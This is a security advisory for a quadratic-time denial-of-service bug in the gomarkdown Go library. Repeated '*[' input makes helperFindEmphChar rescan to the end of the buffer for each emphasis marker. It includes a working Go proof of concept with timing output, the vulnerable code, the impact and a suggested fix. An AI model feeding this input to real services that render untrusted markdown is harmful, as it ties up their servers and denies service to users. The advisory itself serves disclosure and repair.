---
title: 'Quadratic parse time in helperFindEmphChar on a run of unmatched ['
summary: 'A few hundred KB of *[ repeated over and over takes gomarkdown seconds to parse, so one smallish post can tie up a core on anything that renders untrusted markdown.'
ghsa: GHSA-h7w2-xgxh-p66q
repo: gomarkdown/markdown
severity: medium
cwes: [CWE-407]
ecosystem: go
packages:
  - { name: github.com/gomarkdown/markdown, affected: '<= 0.0.0-20260921172736-e177decc3c2f' }
fixes:
  - https://github.com/gomarkdown/markdown/commit/06faf786ee2ba0f1b996866501d5f4d43e35bece
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: kjk, role: remediation_developer }
timeline:
  - { date: 2026-09-23, event: reported }
  - { date: 2026-09-23, event: patched }
  - { date: 2026-09-23, event: published }
---

## Summary

Feeding gomarkdown a document that repeats an emphasis marker followed by an unclosed `[` - the two bytes `*[` over and over - makes parsing take time quadratic in the input length. This is under the default `markdown.ToHTML(input, nil, nil)`, no options set. A body of a few hundred KB pins a CPU core for seconds, so anything that renders markdown from an untrusted source can be stalled with one smallish request.

It's the same shape as GHSA-85vw-wvf9-r522 ("Quadratic parse time in link() on a run of unmatched `[`"). That one was fixed by caching bracket matches in the link path. The emphasis parser does its own scan for the closing bracket and never consults that cache, so it's still quadratic.

## Proof of concept

```go
package main

import (
	"fmt"
	"strings"
	"time"

	"github.com/gomarkdown/markdown"
)

func main() {
	for _, n := range []int{20000, 40000, 80000, 160000} {
		in := []byte(strings.Repeat("*[", n))
		start := time.Now()
		markdown.ToHTML(in, nil, nil)
		fmt.Printf("len=%d took %v\n", len(in), time.Since(start))
	}
}
```

What I get on the current version:

```
len=40000  took 277ms
len=80000  took 1.03s
len=160000 took 4.21s
len=320000 took 16.0s
```

Every time the input doubles the time roughly quadruples. Plain text of the same sizes stays in the low milliseconds.

## Cause

`helperFindEmphChar` in `parser/inline_emphasis.go` runs once per emphasis marker the inline parser meets. When it hits a `[` it scans forward for the matching `]`:

```go
} else if data[i] == '[' {
	tmpI := 0
	i++
	for i < len(data) && data[i] != ']' {
		if tmpI == 0 && data[i] == c {
			tmpI = i
		}
		i++
	}
	i++
	...
	if i >= len(data) {
		return tmpI
	}
```

With no `]` in the buffer that loop runs all the way to the end, then returns `tmpI`, an offset near the start. So each of the many `*` markers kicks off a full-length scan: O(n) work per marker, across O(n) markers.

## Impact

Availability only. A worker rendering untrusted markdown gets held for seconds to minutes on a small input. No memory blowup, no panic, and the output is unaffected.

## Suggested fix

Give the `[` skip in `helperFindEmphChar` the same treatment the link path got after GHSA-85vw: look up the matching `]` in the per-buffer bracket table instead of rescanning, so an unmatched `[` costs O(1).
